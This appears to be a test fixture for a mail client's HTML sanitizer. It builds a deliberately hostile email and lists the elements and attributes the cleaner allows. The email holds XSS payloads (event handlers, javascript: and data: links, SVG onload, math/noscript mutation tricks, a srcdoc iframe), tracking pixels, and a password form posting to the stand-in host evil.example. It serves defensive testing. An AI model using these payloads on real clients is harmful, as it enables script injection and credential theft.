// A synthetic hostile mail HTML body: every way it tries to run a script, load from the
// network, submit a form, navigate or link back to fumi is one the mail page's cleaner
// (src/mail/mail-html.ts) or the frame's policy must stop; remote images may load only
// through fumi's image route, and images plainly there for tracking not at all. Images
// attached to the mail (`cid:`) come from fumi's inline route when the mail has the part
// as a raster image (`hostile-stamp@example.invalid`, not `hostile-svg@example.invalid`).
// `ownHost` is fumi's own host, as the cleaner receives it. `parent.pwnedBy` is set by
// anything that runs.
/** @param {string} ownHost */
export function hostileMailHtml(ownHost) {
  const [name, port] = ownHost.split(":");
  const dotted = port ? `${name}.:${port}` : `${name}.`;
  return `<!DOCTYPE html>
<html onload="parent.pwnedBy='html'"><head>
<meta http-equiv="refresh" content="0;url=https://evil.example/refresh">
<meta charset="iso-8859-1">
<base href="https://evil.example/">
<link rel="stylesheet" href="https://evil.example/sheet.css">
<title>Hostile <img src=x onerror="parent.pwnedBy='title'"></title>
<script>parent.pwnedBy = "script";</script>
<style>p.kept { font-family: serif; } .x { background: url(https://evil.example/style.png); }</style>
</head>
<body onload="parent.pwnedBy='body'" background="https://evil.example/body.png">
<p id="kept" class="kept" style="color: #333" onclick="parent.pwnedBy='onclick'">Kept paragraph</p>
<p><a href="https://shop.example.invalid/item?id=1" onmouseover="parent.pwnedBy='hover'" target="_top">External link</a></p>
<p><a href="mailto:someone@example.invalid">Mail link</a></p>
<p><a href="tel:+81-3-0000-0000">Phone link</a> <a href="#kept" target="_top">Fragment link</a></p>
<p><a href="javascript:parent.pwnedBy='href'">Script link</a></p>
<p><a href=" JaVaScRiPt:parent.pwnedBy='spaced'">Spaced script link</a></p>
<p><a href="/settings">Relative link</a></p>
<p><a href="https://${ownHost}/api/web/fn/synthetic">Own link</a></p>
<p><a href="HTTPS://${ownHost.toUpperCase()}/">Own link in capitals</a></p>
<p><a href="https://user@${ownHost}/">Own link with a user</a></p>
<p><a href="data:text/html,%3Cscript%3Eparent.pwnedBy='data'%3C/script%3E">Data link</a></p>
<p><a href="https://${ownHost}&sol;api/web/fn/synthetic">Own link with a reference</a></p>
<p><a href="https://evil.example&commat;${ownHost}/">Own link behind a reference</a></p>
<p><a href="https://${dotted}/">Own link with a root dot</a></p>
<p><a href="https://shop.example.invalid/?a=1&amp;b=2">Link with two parameters</a></p>
<p>Joined: <<!---->img src=x onerror="parent.pwnedBy='joined'"> <<custom-x>a href="https://${ownHost}/joined">Joined own link</a> <<script></script>meta http-equiv="refresh" content="0;url=https://evil.example/joined"> a < b</p>
<p><a href="https://shop.example.invalid/" ping="https://evil.example/ping" download>Ping link</a></p>
<p><img src="https://evil.example/photo.png" srcset="https://evil.example/2x.png 2x" alt="Remote image"></p>
<p>Tracking: <img src="https://evil.example/t1.png" width="1" height="1" alt=""><img src="https://evil.example/t2.png" style="display: none"><img src="https://evil.example/t3.png" style="width:0;height:0"><img src="https://evil.example/t4.png" hidden><img src="https://evil.example/wf/open?upn=synthetic"><img src="https://evil.example/t5.png" style="opacity: 0"><img src="https://evil.example/t6.png" width="1"><img src="https://evil.example/t7.png" style="visibility:hidden"><img src="https://evil.example/t8.png" width="300" style="width:1px;height:1px"><img src="https://evil.example/open.gif"><img src="https://evil.example/t9.png" width="1" width="600" height="1"></p>
<p><img src="//evil.example/protocol-relative.png" alt="Protocol-relative image"><img src="https://${ownHost}/api/web/fn/synthetic" alt="Own image"><img src="https://10.0.0.1/private.png" alt="Private image"><img src="http://evil.example:8080/port.png" alt="Port image"><img src="https://evil.example/divider.png" width="600" height="1" alt=""><img src="https://evil.example/a.png?x=1&amp;y=2" alt="Image with two parameters"><img src="https://evil.example/confirm.png" alt="Action image"><img src="https://evil.example/dup-first.png" SRC="https://evil.example/dup-second.png" alt="Duplicate source"><img class="mobile" src="https://evil.example/mobile.png" style="display:none;max-height:0" alt="Phone-only image"></p>
<p><img src="data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==" alt="Inline data image" width="1" height="1"></p>
<p><img src="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' onload='parent.pwnedBy=1'/%3E" alt="SVG data image"></p>
<p><img src="x" onerror="parent.pwnedBy='onerror'" alt="Broken image"></p>
<p>Attached: <img src="c&#105;d:hostile-stamp@example.invalid" alt="Attached image"><img src="CID:%3Chostile-stamp@example.invalid%3E" alt="Attached, bracketed"><img src="cid:hostile-svg@example.invalid" alt="Attached SVG"><img src="cid:hostile-stamp@example.invalid" hidden style="background: url(https://evil.example/hidden-attached.png)" alt="Hidden attached"><img src="cid:absent@example.invalid" alt="Absent part"></p>
<svg><script>parent.pwnedBy = "svg";</script><a href="https://evil.example/svg">SVG link</a><image href="https://evil.example/svg.png"/></svg>
<math><mtext><table><mglyph><style><img src=x onerror="parent.pwnedBy='math'"></style></mglyph></table></mtext></math>
<noscript><p title="</noscript><img src=x onerror=parent.pwnedBy='noscript'>"></p></noscript>
<template><img src=x onerror="parent.pwnedBy='template'"></template>
<xmp><img src=x onerror="parent.pwnedBy='xmp'"></xmp>
<iframe src="https://evil.example/frame" srcdoc="<script>parent.parent.pwnedBy='srcdoc'</script>"></iframe>
<object data="https://evil.example/object"></object>
<object><img src="https://evil.example/in-object.png" width="600"></object><canvas><img src="https://evil.example/in-canvas.png"></canvas><svg><foreignObject><img src="https://evil.example/in-svg.png"></foreignObject></svg><template><img src="https://evil.example/in-template.png"></template>
<embed src="https://evil.example/embed">
<video src="https://evil.example/video.mp4" poster="https://evil.example/poster.png"></video>
<audio src="https://evil.example/audio.mp3"></audio>
<form action="https://evil.example/collect" method="post"><input name="password" type="password"><button formaction="https://evil.example/b">Sign in</button></form>
<!-- <img src=x onerror="parent.pwnedBy='comment'"> -->
<table background="https://evil.example/table.png"><tr><td bgcolor="#eeeeee" colspan="2">Kept cell</td></tr></table>
<div style="background: url(https://evil.example/inline.png)">Styled division</div>
<div style="background-image: url(&quot;https://evil.example/quoted.png&quot;), url('/relative.png'), url(data:image/png;base64,iVBORw0KGgo=)">Quoted styles</div>
<p class="x">Styled by class</p>
<div style="color: red" style="background: url(https://evil.example/dup-style.png)">Duplicate style</div>
<details open><summary>Kept summary</summary>Kept details</details>
<marquee>Moving text</marquee>
<custom-element>Custom element text<img src=x onerror="parent.pwnedBy='unwrapped'"></custom-element>
<p class="MsoNormal">Outlook paragraph<o:p>&nbsp;</o:p></p>
<p data-row="1" aria-label="Labelled" role="note" onfocus="parent.pwnedBy='focus'">Labelled paragraph</p>
<listing>Listing text</listing>
<textarea><img src=x onerror="parent.pwnedBy='textarea'"></textarea>
</body></html>`;
}

/** What the cleaned document may hold, as a browser parses it. */
export const allowedElements = new Set([
  "meta",
  "html",
  "head",
  "body",
  "style",
  "a",
  "abbr",
  "address",
  "article",
  "aside",
  "b",
  "bdi",
  "bdo",
  "big",
  "blockquote",
  "br",
  "caption",
  "center",
  "cite",
  "code",
  "col",
  "colgroup",
  "dd",
  "del",
  "details",
  "dfn",
  "div",
  "dl",
  "dt",
  "em",
  "fieldset",
  "figcaption",
  "figure",
  "font",
  "footer",
  "h1",
  "h2",
  "h3",
  "h4",
  "h5",
  "h6",
  "header",
  "hr",
  "i",
  "img",
  "ins",
  "kbd",
  "label",
  "legend",
  "li",
  "main",
  "mark",
  "nav",
  "ol",
  "p",
  "pre",
  "q",
  "rp",
  "rt",
  "ruby",
  "s",
  "samp",
  "section",
  "small",
  "span",
  "strike",
  "strong",
  "sub",
  "summary",
  "sup",
  "table",
  "tbody",
  "td",
  "tfoot",
  "th",
  "thead",
  "time",
  "tr",
  "tt",
  "u",
  "ul",
  "var",
  "wbr",
]);

/**
 * The attributes the cleaned document may hold on any element, besides `aria-*` and
 * `data-*`; links, images and the preface's `meta` also keep the ones `allowedOn` names.
 */
export const allowedAttributes = new Set([
  "abbr",
  "align",
  "alt",
  "axis",
  "bgcolor",
  "border",
  "bordercolor",
  "cellpadding",
  "cellspacing",
  "char",
  "charoff",
  "class",
  "clear",
  "color",
  "cols",
  "colspan",
  "compact",
  "datetime",
  "dir",
  "face",
  "frame",
  "headers",
  "height",
  "hidden",
  "hspace",
  "id",
  "lang",
  "name",
  "noshade",
  "nowrap",
  "open",
  "reversed",
  "role",
  "rows",
  "rowspan",
  "rules",
  "scope",
  "size",
  "span",
  "start",
  "style",
  "summary",
  "title",
  "translate",
  "type",
  "valign",
  "value",
  "vspace",
  "width",
  "xml:lang",
]);
export const allowedOn = {
  a: ["href", "target", "rel"],
  img: ["src", "loading"],
  meta: ["charset"],
  body: ["background"],
  table: ["background"],
  tr: ["background"],
  td: ["background"],
  th: ["background"],
};
